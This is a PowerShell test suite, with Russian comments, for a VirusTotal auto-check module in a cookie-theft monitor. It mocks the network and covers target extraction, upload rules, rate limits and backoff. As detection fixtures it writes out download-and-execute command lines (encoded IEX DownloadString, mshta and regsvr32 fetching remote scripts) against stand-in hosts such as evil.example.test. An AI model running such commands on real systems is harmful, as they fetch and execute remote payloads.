# ============================================================
#  Проверка автопроверки VirusTotal (lib\VtAuto.ps1): что к чему
#  относится, что можно отправлять, очередь, квота и пауза на 429.
#
#  powershell -NoProfile -ExecutionPolicy Bypass -File tests\VtTargets.Tests.ps1
#
#  В сеть не ходит: Invoke-RestMethod подменён здесь же, все файлы —
#  синтетические, во временной папке. Код возврата — число провалов.
# ============================================================
param([string]$Root = (Split-Path -Parent $PSScriptRoot))
$ErrorActionPreference = 'Continue'
$work = Join-Path ([IO.Path]::GetTempPath()) 'cookieguard-vt-test'
if (Test-Path $work) { Remove-Item -Recurse -Force $work }
New-Item -ItemType Directory -Force $work | Out-Null

. (Join-Path $Root 'lib\Core.ps1')
. (Join-Path $Root 'lib\Checks.ps1')
. (Join-Path $Root 'lib\Trust.ps1')
. (Join-Path $Root 'lib\Monitor.ps1')
. (Join-Path $Root 'lib\VirusTotal.ps1')
. (Join-Path $Root 'lib\VtAuto.ps1')
function Get-CgDataRoot { $work }
$ErrorActionPreference = 'Continue'

$fail = 0
function Check([string]$Name, [bool]$Ok, [string]$Got = '') {
    if ($Ok) { "  ok   $Name" } else { $script:fail++; "  FAIL $Name  -> $Got" }
}

# ---------- подмена сети ----------
$script:Http = New-Object System.Collections.ArrayList
$script:Reply = { param($Method, $Uri) 404 }
function Invoke-RestMethod {
    param($Uri, $Headers, $Method = 'Get', $Body, $ContentType, $TimeoutSec, $ErrorAction)
    $null = $script:Http.Add(("{0} {1}" -f "$Method".ToUpperInvariant(), $Uri))
    $r = & $script:Reply "$Method".ToUpperInvariant() "$Uri"
    if ($r -is [int]) { $ex = New-Object System.Exception "HTTP $r"; $ex.Data['StatusCode'] = $r; throw $ex }
    return $r
}
function New-Stats([int]$Mal, [int]$Harm = 60) {
    [PSCustomObject]@{ data = [PSCustomObject]@{ id = 'x'; attributes = [PSCustomObject]@{
        last_analysis_stats = [PSCustomObject]@{ malicious = $Mal; suspicious = 0; undetected = 10; harmless = $Harm } } } }
}
function Reset-Vt {
    foreach ($f in @('vt-auto.json', 'vt-inbox.jsonl', 'vt-alerts.jsonl', 'vt-verdicts.json', 'vt-worker-start.json')) {
        Remove-Item -LiteralPath (Join-Path (Get-CgDir 'state') $f) -Force -ErrorAction SilentlyContinue
    }
    Get-ChildItem -LiteralPath (Get-CgDir 'state') -Filter '*.tmp' -ErrorAction SilentlyContinue | Remove-Item -Force -ErrorAction SilentlyContinue
    $script:Http.Clear()
}
function New-Bin([string]$Path, [int]$Size = 300) {
    New-Item -ItemType Directory -Force (Split-Path -Parent $Path) | Out-Null
    $b = New-Object byte[] $Size; $b[0] = 0x4D; $b[1] = 0x5A
    # своё содержимое у каждого файла — разные отпечатки
    $g = [guid]::NewGuid().ToByteArray(); [Array]::Copy($g, 0, $b, 2, 16)
    [IO.File]::WriteAllBytes($Path, $b)
    return $Path
}
function New-Text([string]$Path, [string]$Text) {
    New-Item -ItemType Directory -Force (Split-Path -Parent $Path) | Out-Null
    [IO.File]::WriteAllText($Path, $Text + "`n# " + [guid]::NewGuid())
    return $Path
}
function Proc([string]$Name, [string]$Path, [string]$Cmd, [string]$Parent = 'explorer.exe', [string]$ParentPath = '', [string]$ParentCmd = '', [string]$Wd = '') {
    [PSCustomObject]@{ Id = 0; Name = $Name; Path = $Path; CommandLine = $Cmd; ParentName = $Parent; ParentPath = $ParentPath
                       ParentCommandLine = $ParentCmd; Ancestors = @(); WorkingDir = $Wd }
}
# запятая: функция иначе развернула бы массив из одного элемента
function Files($R) { return , @($R.Targets | Where-Object { $_.Kind -eq 'file' }) }
function Urls($R) { return , @($R.Targets | Where-Object { $_.Kind -eq 'url' }) }

$ps = Join-Path $env:windir 'System32\WindowsPowerShell\v1.0\powershell.exe'

'--- что к чему относится'
$script1 = New-Text (Join-Path $work 'proj\steal.ps1') 'Get-ChildItem'
$r = Get-CgVtTargets (Proc 'powershell.exe' $ps ('"{0}" -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File "{1}"' -f $ps, $script1))
Check 'powershell -File script -> the script' ((Files $r).Count -eq 1 -and (Files $r)[0].Value -ieq $script1 -and (Files $r)[0].Role -eq 'payload') (($r.Targets | ForEach-Object { "$($_.Kind):$($_.Value)" }) -join '; ')
Check 'powershell.exe itself is not a target' (-not @($r.Targets | Where-Object { $_.Value -ieq $ps }).Count)
Check 'why-line says the system file is useless to check' (@($r.Notes | Where-Object { $_ -match 'powershell\.exe — системный файл Windows' }).Count -eq 1) ($r.Notes -join ' | ')

$r = Get-CgVtTargets (Proc 'powershell.exe' $ps ('powershell.exe -nop -w hidden "{0}"' -f $script1))
Check 'powershell positional script -> the script' ((Files $r).Count -eq 1 -and (Files $r)[0].Value -ieq $script1)

$enc = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes("IEX (New-Object Net.WebClient).DownloadString('http://evil.example.test/stage2.ps1')"))
$r = Get-CgVtTargets (Proc 'powershell.exe' $ps "powershell.exe -NoP -NonI -W Hidden -enc $enc")
Check '-EncodedCommand with URL -> url target' ((Urls $r).Count -eq 1 -and (Urls $r)[0].Value -eq 'http://evil.example.test/stage2.ps1') (($r.Targets | ForEach-Object { "$($_.Kind):$($_.Value)" }) -join '; ')
Check '-EncodedCommand url why says hidden' ((Urls $r)[0].Why -match 'скрытой') "$((Urls $r)[0].Why)"
Check '-EncodedCommand inline text stays local (note)' (@($r.Notes | Where-Object { $_ -match 'встроенная' }).Count -eq 1)

$dll = New-Bin (Join-Path $work 'drop\evil.dll')
$r = Get-CgVtTargets (Proc 'rundll32.exe' (Join-Path $env:windir 'System32\rundll32.exe') ('rundll32.exe "{0}",DllRegisterServer' -f $dll))
Check 'rundll32 dll,entry -> the dll' ((Files $r).Count -eq 1 -and (Files $r)[0].Value -ieq $dll -and (Files $r)[0].Why -match 'библиотека') (($r.Targets | ForEach-Object { $_.Value }) -join '; ')
$r = Get-CgVtTargets (Proc 'rundll32.exe' (Join-Path $env:windir 'System32\rundll32.exe') 'rundll32.exe shell32.dll,Control_RunDLL desk.cpl')
Check 'rundll32 shell32.dll -> nothing, signed system dll' (-not (Files $r).Count -and @($r.Notes | Where-Object { $_ -match 'shell32\.dll' }).Count) (($r.Notes) -join ' | ')

$r = Get-CgVtTargets (Proc 'mshta.exe' (Join-Path $env:windir 'System32\mshta.exe') 'mshta.exe https://bad.example.test/x.hta')
Check 'mshta url -> url target' ((Urls $r).Count -eq 1 -and (Urls $r)[0].Value -eq 'https://bad.example.test/x.hta') (($r.Targets | ForEach-Object { $_.Value }) -join '; ')
$r = Get-CgVtTargets (Proc 'regsvr32.exe' (Join-Path $env:windir 'System32\regsvr32.exe') 'regsvr32 /s /n /u /i:http://bad.example.test/file.sct scrobj.dll')
Check 'regsvr32 /i:url scrobj.dll -> url, not scrobj' ((Urls $r).Count -eq 1 -and -not (Files $r).Count) (($r.Targets | ForEach-Object { $_.Value }) -join '; ')

$server = New-Text (Join-Path $work 'GameDev\studio\server.mjs') 'import x from "y"'
$nodeExe = 'C:\Program Files\nodejs\node.exe'
$r = Get-CgVtTargets (Proc 'powershell.exe' $ps 'powershell.exe -NoProfile -Command Get-Process' 'node.exe' $nodeExe ('"{0}" {1}' -f $nodeExe, $server))
$sv = @(Files $r | Where-Object { $_.Value -ieq $server })
Check 'node server.mjs spawned powershell -> server.mjs' ($sv.Count -eq 1 -and $sv[0].Role -eq 'parent-payload') (($r.Targets | ForEach-Object { "$($_.Role):$($_.Value)" }) -join '; ')
Check 'chain names what belongs to what' ($sv.Count -and $sv[0].Chain -eq 'server.mjs (его запускал node.exe) → powershell.exe') "$($sv[0].Chain)"
Check 'node.exe itself is not a target' (-not @($r.Targets | Where-Object { $_.Value -ieq $nodeExe }).Count)

$r = Get-CgVtTargets (Proc 'powershell.exe' $ps 'powershell.exe -Command Get-Process' 'node.exe' $nodeExe 'node server.mjs')
$nf = @(Files $r | Where-Object { -not $_.Found })
Check 'relative parent script, cwd unknown -> said "not found", not guessed' ($nf.Count -eq 1 -and $nf[0].Why -match 'не найден') (($r.Targets | ForEach-Object { "$($_.Found):$($_.Value)" }) -join '; ')

$bat = New-Text (Join-Path $work 'tools\start.bat') '@echo off'
$r = Get-CgVtTargets (Proc 'cmd.exe' (Join-Path $env:windir 'System32\cmd.exe') 'cmd.exe /d /s /c "start.bat --fast"' 'explorer.exe' '' '' (Join-Path $work 'tools'))
Check 'cmd /c relative .bat resolved in working dir' ((Files $r).Count -eq 1 -and (Files $r)[0].Value -ieq $bat -and (Files $r)[0].Found) (($r.Targets | ForEach-Object { "$($_.Found):$($_.Value)" }) -join '; ')
$r = Get-CgVtTargets (Proc 'cmd.exe' (Join-Path $env:windir 'System32\cmd.exe') ('cmd /c node "{0}"' -f $server))
Check 'cmd /c node script.mjs -> script' ((Files $r).Count -eq 1 -and (Files $r)[0].Value -ieq $server)

$setup = New-Bin (Join-Path $work 'Downloads\setup.exe')
$r = Get-CgVtTargets (Proc 'setup.exe' $setup ('"{0}"' -f $setup))
Check 'unsigned exe in Downloads -> the exe itself' ((Files $r).Count -eq 1 -and (Files $r)[0].Value -ieq $setup -and (Files $r)[0].Role -eq 'image') (($r.Targets | ForEach-Object { $_.Value }) -join '; ')

$r = Get-CgVtTargets (Proc 'powershell.exe' $ps 'powershell.exe -NoProfile -Command Get-Process' 'explorer.exe')
Check 'trusted system host with nothing else -> no targets' (-not $r.Targets.Count) (($r.Targets | ForEach-Object { $_.Value }) -join '; ')
Check 'trusted system host -> a why-line' ($r.Notes.Count -ge 1 -and ($r.Notes -join ' ') -match 'бесполезно') ($r.Notes -join ' | ')

'--- данные браузера и документы не трогаем'
$ud = 'C:\Users\x\AppData\Local\Google\Chrome\User Data\Default'
Check 'cookie DB is never a target'          (Test-CgVtNeverTarget "$ud\Network\Cookies")
Check 'script inside User Data never target' (Test-CgVtNeverTarget "$ud\Extensions\abc\1.0\bg.js")
Check 'Firefox profile never target'         (Test-CgVtNeverTarget 'C:\Users\x\AppData\Roaming\Mozilla\Firefox\Profiles\a.default\cookies.sqlite')
Check 'document never target'                (Test-CgVtNeverTarget 'C:\Users\x\Documents\report.docx')
Check 'program is a target'                  (-not (Test-CgVtNeverTarget $setup))
$r = Get-CgVtTargets (Proc 'python.exe' 'C:\nope\python.exe' "python.exe `"$ud\steal.py`"")
Check 'payload under User Data -> no target' (-not @($r.Targets | Where-Object { $_.Value -match '\\User Data\\' }).Count) (($r.Targets | ForEach-Object { $_.Value }) -join '; ')
$r = Get-CgVtEventTargets (New-CgEvent 'CRIT' 'Копия' 'ПОЯВИЛАСЬ КОПИЯ БАЗЫ COOKIE ВНЕ ПАПКИ БРАУЗЕРА' 'x' '' (Join-Path $work 'Downloads\Cookies'))
Check 'copy event -> no file target, a why-line' (-not $r.Targets.Count -and $r.Notes.Count -eq 1)

'--- события монитора'
$mod = New-Bin (Join-Path $work 'overlay\hook64.dll')
$e = New-CgEvent 'WARN' 'Агент' 'Неподписанный модуль внутри браузера: hook64.dll' "Модуль:   $mod`nБраузер:  C:\Program Files\Google\Chrome\Application\chrome.exe (PID 4242)" 'hook64.dll' $mod 4242
$r = Get-CgVtEventTargets $e
Check 'injected module -> the module' ($r.Targets.Count -eq 1 -and $r.Targets[0].Value -ieq $mod -and $r.Targets[0].Role -eq 'module' -and $r.Targets[0].Chain -eq 'hook64.dll → chrome.exe') (($r.Targets | ForEach-Object { "$($_.Role):$($_.Chain)" }) -join '; ')
$e = New-CgEvent 'WARN' 'Сеть' 'x' 'x' 'setup.exe' $setup 0
Add-Member -InputObject $e -NotePropertyName Remote -NotePropertyValue 'c2.example.test:443'
$r = Get-CgVtEventTargets $e
Check 'network event -> domain and the unsigned program' (@($r.Targets | Where-Object { $_.Kind -eq 'domain' -and $_.Value -eq 'c2.example.test' }).Count -eq 1 -and (Files $r).Count -eq 1) (($r.Targets | ForEach-Object { "$($_.Kind):$($_.Value)" }) -join '; ')
$e = New-CgEvent 'WARN' 'Сеть' 'x' 'x' 'setup.exe' $setup 0
Add-Member -InputObject $e -NotePropertyName Remote -NotePropertyValue 'api.telegram.org'
$r = Get-CgVtEventTargets $e
Check 'telegram channel -> no domain target, a why-line' (-not @($r.Targets | Where-Object { $_.Kind -eq 'domain' }).Count -and ($r.Notes -join ' ') -match 'настоящий сервис')
$e = New-CgEvent 'CRIT' 'Доступ' 'ПОСТОРОННЯЯ ПРОГРАММА ЧИТАЕТ БАЗУ COOKIE: setup.exe' "Файл: $ud\Network\Cookies`nКоманда:    `"$setup`"" 'setup.exe' $setup 0
$r = Get-CgVtEventTargets $e
Check 'cookie access -> the accessor, not the cookie DB' ((Files $r).Count -eq 1 -and (Files $r)[0].Value -ieq $setup)

'--- что можно отправить целиком'
$on = [PSCustomObject]@{ VtUpload = $true }; $off = [PSCustomObject]@{ VtUpload = $false }
Check 'unknown exe, setting on -> upload'    ((Test-CgVtUploadable $setup $on).Ok)
Check 'setting off -> no upload'             (-not (Test-CgVtUploadable $setup $off).Ok)
$big = Join-Path $work 'big\huge.exe'; New-Item -ItemType Directory -Force (Split-Path -Parent $big) | Out-Null
$fs = [IO.File]::Create($big); $fs.SetLength(33MB); $fs.Dispose()
Check 'over 32 MB -> no upload'              (-not (Test-CgVtUploadable $big $on).Ok) (Test-CgVtUploadable $big $on).Why
$doc = New-Text (Join-Path $work 'docs\notes.docx') 'x'
Check 'document -> no upload'                (-not (Test-CgVtUploadable $doc $on).Ok)
$zip = New-Text (Join-Path $work 'docs\pack.zip') 'x'
Check 'archive -> no upload'                 (-not (Test-CgVtUploadable $zip $on).Ok)
$txt = New-Text (Join-Path $work 'docs\readme.txt') 'x'
Check 'text file -> no upload'               (-not (Test-CgVtUploadable $txt $on).Ok)
$sec = New-Text (Join-Path $work 'proj\deploy.ps1') ('$token = "ghp_' + ('a' * 36) + '"')
Check 'own script with a token -> no upload' (-not (Test-CgVtUploadable $sec $on).Ok) (Test-CgVtUploadable $sec $on).Why
Check 'plain script -> upload'               ((Test-CgVtUploadable $script1 $on).Ok)

'--- очередь, квота, пауза'
Set-CgVtKey 'test-key-not-real'
$key = Get-CgVtKey
$ev = New-CgEvent 'WARN' 'Процесс' 'Запустился подозрительный процесс: test' 'x' 'x.exe' '' 0
function Q($Kind, $Value) { [PSCustomObject]@{ Kind = $Kind; Value = $Value; Role = 'remote'; Why = 'w'; Chain = "c $Value"; ProcId = 0; Found = $true } }

Reset-Vt
$script:Reply = { param($m, $u) New-Stats 0 }
$null = Add-CgVtQueue @(1..6 | ForEach-Object { Q 'domain' "d$_.example.test" }) $ev
$t0 = Get-Date
$acts = @(1..6 | ForEach-Object { (Invoke-CgVtWorkerStep $key $on $t0).Action })
Check '4 requests per minute, then wait' ($script:Http.Count -eq 4 -and $acts[4] -eq 'wait' -and $acts[5] -eq 'wait') ("http=$($script:Http.Count) " + ($acts -join ','))
$w = Invoke-CgVtWorkerStep $key $on $t0
Check 'wait is under a minute' ($w.WaitSec -ge 1 -and $w.WaitSec -le 60) "$($w.WaitSec)"
$a = Invoke-CgVtWorkerStep $key $on $t0.AddSeconds(61)
Check 'after a minute the next request goes' ($a.Action -eq 'http' -and $script:Http.Count -eq 5) "$($a.Action) http=$($script:Http.Count)"

Reset-Vt
$st = Read-CgVtAutoState; $st.Rate.Day = (Get-Date).ToUniversalTime().ToString('yyyy-MM-dd'); $st.Rate.DayCount = 480; Save-CgVtAutoState $st
$null = Add-CgVtQueue @(Q 'domain' 'day.example.test') $ev
$a = Invoke-CgVtWorkerStep $key $on (Get-Date)
Check 'daily cap -> wait, no request' ($a.Action -eq 'wait' -and $a.WaitSec -gt 0 -and $script:Http.Count -eq 0) "$($a.Action) $($a.WaitSec)"
Check 'daily cap -> guard does not start the worker' (-not (Test-CgVtWorkerNeeded (Get-Date).AddSeconds(1)))

Reset-Vt
$script:Reply = { param($m, $u) 429 }
$null = Add-CgVtQueue @(Q 'domain' 'busy.example.test') $ev
$t0 = Get-Date
$a = Invoke-CgVtWorkerStep $key $on $t0
$st = Read-CgVtAutoState
Check '429 -> back off a minute, item kept' ($a.Action -eq 'wait' -and $a.WaitSec -ge 59 -and $st.Queue.Count -eq 1) "$($a.Action) $($a.WaitSec) q=$($st.Queue.Count)"
$a = Invoke-CgVtWorkerStep $key $on $t0.AddSeconds(30)
Check 'during back-off no request' ($a.Action -eq 'wait' -and $script:Http.Count -eq 1) "$($a.Action) http=$($script:Http.Count)"
$a = Invoke-CgVtWorkerStep $key $on $t0.AddSeconds(61)
$st = Read-CgVtAutoState
Check 'second 429 doubles the pause' ([int]$st.Rate.Backoff -eq 120 -and $script:Http.Count -eq 2) "backoff=$($st.Rate.Backoff)"
$script:Reply = { param($m, $u) New-Stats 0 }
$a = Invoke-CgVtWorkerStep $key $on $t0.AddSeconds(190)
$st = Read-CgVtAutoState
Check 'after back-off the check completes' ($a.Action -eq 'http' -and $st.Queue.Count -eq 0 -and [int]$st.Rate.Backoff -eq 0) "$($a.Action) q=$($st.Queue.Count)"

Reset-Vt
$known = New-Bin (Join-Path $work 'cache\known.exe')
$h = Get-CgHash $known
Save-CgVtVerdict $h ([PSCustomObject]@{ Status = 'known'; Malicious = 0; Suspicious = 0; Total = 70; Label = ''; Name = ''; Checked = (Get-Date).ToString('o') })
$null = Add-CgVtQueue @(Q 'file' $known) $ev
$a = Invoke-CgVtWorkerStep $key $on (Get-Date)
Check 'cache hit -> no HTTP' ($a.Action -eq 'cache' -and $script:Http.Count -eq 0) "$($a.Action) http=$($script:Http.Count)"

Reset-Vt
$a = Invoke-CgVtWorkerStep '' $on (Get-Date)
Check 'no key -> stop, nothing sent' ($a.Action -eq 'stop' -and $script:Http.Count -eq 0)

'--- отправка неизвестного файла и тревога по цепочке'
Reset-Vt
$script:Reply = {
    param($m, $u)
    if ($m -eq 'GET' -and $u -match '/files/') { return 404 }
    if ($m -eq 'POST' -and $u -match '/files$') { return [PSCustomObject]@{ data = [PSCustomObject]@{ type = 'analysis'; id = 'an-1' } } }
    if ($m -eq 'GET' -and $u -match '/analyses/an-1$') {
        return [PSCustomObject]@{ data = [PSCustomObject]@{ attributes = [PSCustomObject]@{ status = 'completed'
            stats = [PSCustomObject]@{ malicious = 12; suspicious = 1; undetected = 50; harmless = 7 } } } }
    }
    return 500
}
$r = Get-CgVtTargets (Proc 'powershell.exe' $ps 'powershell.exe -NoProfile -Command Get-Process' 'node.exe' $nodeExe ('"{0}" {1}' -f $nodeExe, $server))
$evc = New-CgEvent 'CRIT' 'Процесс' 'Запустился подозрительный процесс: powershell.exe (риск 80)' 'x' 'powershell.exe' $ps 0
$null = Add-CgVtQueue $r.Targets $evc
$t0 = Get-Date
$a1 = Invoke-CgVtWorkerStep $key $on $t0
$a2 = Invoke-CgVtWorkerStep $key $on $t0.AddSeconds(1)
$st = Read-CgVtAutoState
Check 'unknown file -> lookup, then upload' ($a1.Action -eq 'http' -and $a2.Action -eq 'http' -and @($script:Http | Where-Object { $_ -like 'POST *files' }).Count -eq 1) ($script:Http -join ' | ')
Check 'upload recorded' ($st.Uploads.Count -eq 1 -and "$($st.Uploads[0].path)" -ieq $server) "$($st.Uploads.Count)"
$a3 = Invoke-CgVtWorkerStep $key $on $t0.AddSeconds(2)
Check 'analysis polled later, not at once' ($a3.Action -eq 'wait' -and $script:Http.Count -eq 2) "$($a3.Action) http=$($script:Http.Count)"
$a4 = Invoke-CgVtWorkerStep $key $on $t0.AddSeconds(62)
$al = @(Receive-CgVtAlerts)
Check 'malicious verdict -> follow-up CRIT' ($al.Count -eq 1 -and $al[0].Severity -eq 'CRIT' -and $al[0].Kind -eq 'VirusTotal') "$($al.Count)"
Check 'follow-up names the chain' ($al.Count -and $al[0].Title -match [regex]::Escape('server.mjs (его запускал node.exe) → powershell.exe')) "$($al[0].Title)"
Check 'follow-up points at the script, for quarantine' ($al.Count -and $al[0].Path -ieq $server -and $al[0].Hash) "$($al[0].Path)"
Check 'follow-up refers to the alert' ($al.Count -and $al[0].Ref -eq $evc.EvId)

Reset-Vt
$off2 = [PSCustomObject]@{ VtUpload = $false }
$unk = New-Bin (Join-Path $work 'cache\unknown.exe')
$null = Add-CgVtQueue @(Q 'file' $unk) $ev
$null = Invoke-CgVtWorkerStep $key $off2 (Get-Date)
$st = Read-CgVtAutoState
Check 'upload off -> lookup only, never POST' (-not @($script:Http | Where-Object { $_ -like 'POST *' }).Count -and $st.Queue.Count -eq 0) ($script:Http -join ' | ')

'--- рядом с тревогой'
Reset-Vt
$e = New-CgEvent 'WARN' 'Процесс' 'Запустился подозрительный процесс: setup.exe (риск 50)' "Команда: `"$setup`"" 'setup.exe' $setup 0
Add-CgVtEventTargets $e
Check 'targets ride with the event' (@($e.VtTargets).Count -eq 1)
$ib = Get-CgVtInboxPath
Check 'with a key the targets are queued' ((Test-Path $ib) -and @(Get-Content $ib).Count -eq 1)
Write-CgEventRecord $e 'test'
$back = ConvertFrom-CgEventRecord (@(Get-Content -LiteralPath (Get-CgEventLogPath) -Encoding UTF8)[-1])
Check 'event record keeps targets and id' (@($back.VtTargets).Count -eq 1 -and $back.VtTargets[0].Value -ieq $setup -and $back.EvId -eq $e.EvId)
$blk = Format-CgVtEventBlock $back
Check 'detail block says what and why' ($blk -match 'Проверяем: setup\.exe' -and $blk -match 'Почему:' -and $blk -match 'в очереди') $blk
Remove-Item -LiteralPath (Get-CgVtKeyPath) -Force
Reset-Vt
$e2 = New-CgEvent 'WARN' 'Процесс' 'x' "Команда: `"$setup`"" 'setup.exe' $setup 0
Add-CgVtEventTargets $e2
Check 'no key -> nothing queued' (-not (Test-Path $ib))
Check 'no key -> block hints at the free key' ((Format-CgVtEventBlock $e2) -match 'Бесплатный ключ')

'--- адреса: секреты в пути и внутренние имена'
Check 'slack webhook -> secret'       (Test-CgVtSecretUrl 'https://hooks.slack.com/services/T0000/B0000/abcdefghijklmnop')
Check 'discord webhook -> secret'     (Test-CgVtSecretUrl 'https://discord.com/api/webhooks/123456/abcdef')
Check 'telegram bot path -> secret'   (Test-CgVtSecretUrl 'https://api.telegram.org/bot123456789:AAHabc/sendDocument')
Check 'signed blob url -> secret'     (Test-CgVtSecretUrl 'https://acct.blob.core.windows.net/c/file.exe?sv=2020&sig=abc')
Check 'token-like segment -> secret'  (Test-CgVtSecretUrl 'https://cdn.example.test/dl/a8F3kL9mQ2xR7tV4bN6pZ1wY/payload.ps1')
Check 'plain url -> not secret'       (-not (Test-CgVtSecretUrl 'https://bad.example.test/x.hta'))
Check 'versioned file name -> not secret' (-not (Test-CgVtSecretUrl 'https://example.test/files/setup-2.4.1-x64.exe'))
$r = Get-CgVtTargets (Proc 'mshta.exe' (Join-Path $env:windir 'System32\mshta.exe') 'mshta.exe https://cdn.example.test/dl/a8F3kL9mQ2xR7tV4bN6pZ1wY/payload.hta')
Check 'secret url -> no url target, domain only' (-not (Urls $r).Count -and @($r.Targets | Where-Object { $_.Kind -eq 'domain' -and $_.Value -eq 'cdn.example.test' }).Count -eq 1) (($r.Targets | ForEach-Object { "$($_.Kind):$($_.Value)" }) -join '; ')
foreach ($hn in @('fcbarcelona.com', 'x.landing.io', 'localhost.example.com', '10.example.com', '8.8.8.8', 'fdroid.org')) {
    Check "public host: $hn" (-not (Test-CgVtPrivateHost $hn))
}
foreach ($hn in @('localhost', 'printer.local', 'nas.lan', '10.1.2.3', '192.168.0.1', '172.20.1.1', '127.0.0.1', '::1', 'fe80::1', 'fd12:3456::1', '')) {
    Check "private host: '$hn'" (Test-CgVtPrivateHost $hn)
}

'--- что можно отправлять: кодировки, проект, родитель'
$on = [PSCustomObject]@{ VtUpload = $true }
$u16 = Join-Path $work 'enc\u16.ps1'; New-Item -ItemType Directory -Force (Split-Path -Parent $u16) | Out-Null
[IO.File]::WriteAllText($u16, '$x = 1' + "`r`n" + '$api_key = "Abcdef1234567890"' + "`r`n", [Text.Encoding]::Unicode)
Check 'UTF-16 LE with BOM: key found'   (Test-CgVtSecretText $u16)
$u16n = Join-Path $work 'enc\u16n.ps1'
[IO.File]::WriteAllBytes($u16n, [Text.Encoding]::Unicode.GetBytes('$token = "Abcdef1234567890"' + "`r`n"))
Check 'UTF-16 LE without BOM: key found' (Test-CgVtSecretText $u16n)
$u16b = Join-Path $work 'enc\u16b.ps1'
[IO.File]::WriteAllText($u16b, '$secret = "Abcdef1234567890"', [Text.Encoding]::BigEndianUnicode)
Check 'UTF-16 BE with BOM: key found'   (Test-CgVtSecretText $u16b)
$b1 = New-Text (Join-Path $work 'enc\run.bat') "@echo off`r`nset TOKEN=abcd1234efgh5678`r`nnode x.js"
Check 'set TOKEN=... unquoted: found'   (Test-CgVtSecretText $b1)
$b2 = New-Text (Join-Path $work 'enc\cfg.js') "const cfg = {`n  API_KEY: abcd1234efgh5678`n}"
Check 'API_KEY: ... unquoted: found'    (Test-CgVtSecretText $b2)
$b3 = New-Text (Join-Path $work 'enc\login.cmd') 'tool.exe password=hunter2hunter2'
Check 'password=... unquoted: found'    (Test-CgVtSecretText $b3)
$b4 = New-Text (Join-Path $work 'enc\plain.ps1') "`$password = Read-Host 'pass'`n`$token = `$env:MY_TOKEN"
Check 'variables, no literal secret: not found' (-not (Test-CgVtSecretText $b4))
$repo = Join-Path $work 'repo'
New-Item -ItemType Directory -Force (Join-Path $repo '.git') | Out-Null
$inRepo = New-Text (Join-Path $repo 'src\deep\tool.ps1') 'Write-Host 1'
$u = Test-CgVtUploadable $inRepo $on
Check 'file in a git project -> hash only' (-not $u.Ok -and $u.Why -match '\.git') $u.Why
$wt = Join-Path $work 'worktree'
New-Item -ItemType Directory -Force $wt | Out-Null
[IO.File]::WriteAllText((Join-Path $wt '.git'), 'gitdir: elsewhere')
$inWt = New-Text (Join-Path $wt 'run.ps1') 'Write-Host 1'
Check '.git as a file (worktree) counts too' (-not (Test-CgVtUploadable $inWt $on).Ok)
$pp = New-Text (Join-Path $work 'pp\build.js') 'console.log(1)'
$u = Test-CgVtUploadable $pp $on 'parent-payload' 'WARN'
Check 'parent payload on WARN -> hash only' (-not $u.Ok -and $u.Why -match 'хешу') $u.Why
Check 'parent payload on CRIT -> may upload' ((Test-CgVtUploadable $pp $on 'parent-payload' 'CRIT').Ok)
Check 'parent image on WARN -> hash only' (-not (Test-CgVtUploadable (New-Bin (Join-Path $work 'pp\tool.exe')) $on 'parent' 'WARN').Ok)

'--- тот же ли процесс'
$me = Get-CgVtProcIdentity $PID
Check 'own identity has image and start' ($me -and $me.Img -and $me.Start) "$($me.Img) $($me.Start)"
Check 'same pid, image, start -> same'   (Test-CgVtSameProcess $PID $me.Img $me.Start)
Check 'other start time -> not same'     (-not (Test-CgVtSameProcess $PID $me.Img ((ConvertTo-CgVtDate $me.Start).AddMinutes(-5).ToString('o'))))
Check 'other image -> not same'          (-not (Test-CgVtSameProcess $PID 'C:\Windows\notepad.exe' $me.Start))
Check 'no identity recorded -> not same' (-not (Test-CgVtSameProcess $PID '' ''))
$pc = Get-CgVtProcCommand $PID '' (Get-Date)
Check 'ancestor created before child -> command kept' ([bool]$pc.CommandLine)
$pc = Get-CgVtProcCommand $PID '' (Get-Date).AddYears(-1)
Check 'live pid newer than child -> treated as gone' (-not $pc.CommandLine)
$evp = New-CgEvent 'WARN' 'Процесс' 'x' 'x' '' '' $PID
$r = Get-CgVtEventTargets $evp
Check 'event without name and path -> live pid not trusted' (-not $r.Targets.Count -and -not @($r.Notes | Where-Object { $_ -match 'powershell' }).Count) (($r.Notes) -join ' | ')
$walk = [PSCustomObject]@{ Id = 0; Name = 'cmd.exe'; Path = (Join-Path $env:windir 'System32\cmd.exe'); CommandLine = 'cmd /c ver'
    Ancestors = @([PSCustomObject]@{ Id = $PID; Name = (Split-Path -Leaf $me.Img); Path = $me.Img; CommandLine = '' }); Started = (Get-Date).AddYears(-1) }
$r = Get-CgVtTargets $walk
Check 'ancestor walk skips a reused pid' (-not @($r.Targets | Where-Object { $_.Role -like 'parent*' }).Count) (($r.Targets | ForEach-Object { "$($_.Role):$($_.Value)" }) -join '; ')

Reset-Vt
Set-CgVtKey 'test-key-not-real'
$mod = [PSCustomObject]@{ Kind = 'file'; Value = (New-Bin (Join-Path $work 'mod\x.dll')); Role = 'module'; Why = 'w'; Chain = 'c'; ProcId = $PID; Found = $true }
$img = [PSCustomObject]@{ Kind = 'file'; Value = (New-Bin (Join-Path $work 'mod\y.exe')); Role = 'image'; Why = 'w'; Chain = 'c'; ProcId = $PID; Found = $true }
$null = Add-CgVtQueue @($mod, $img) $ev
$lines = @(Get-Content (Get-CgVtInboxPath) | ForEach-Object { $_ | ConvertFrom-Json })
Check 'module target never keeps a pid' (@($lines | Where-Object { $_.role -eq 'module' })[0].pid -eq 0)
$il = @($lines | Where-Object { $_.role -eq 'image' })[0]
Check 'image target keeps pid with image and start' ($il.pid -eq $PID -and $il.pimg -ieq $me.Img -and $il.pstart) "$($il.pid) $($il.pimg)"

Reset-Vt
$ap = Get-CgVtAlertsPath
$ok = [ordered]@{ sev = 'CRIT'; title = 't-ok'; detail = 'd'; proc = 'p'; path = 'C:\x.exe'; pid = $PID; pimg = $me.Img; pstart = $me.Start; hash = ''; ref = '' }
$stale = [ordered]@{ sev = 'CRIT'; title = 't-stale'; detail = 'd'; proc = 'p'; path = 'C:\x.exe'; pid = $PID; pimg = $me.Img; pstart = ((ConvertTo-CgVtDate $me.Start).AddHours(-3).ToString('o')); hash = ''; ref = '' }
$null = Add-CgVtLine $ap (ConvertTo-Json -InputObject $ok -Compress)
$null = Add-CgVtLine $ap (ConvertTo-Json -InputObject $stale -Compress)
$al = @(Receive-CgVtAlerts)
Check 'alert for the same process keeps its pid' (@($al | Where-Object { $_.Title -eq 't-ok' })[0].ProcId -eq $PID)
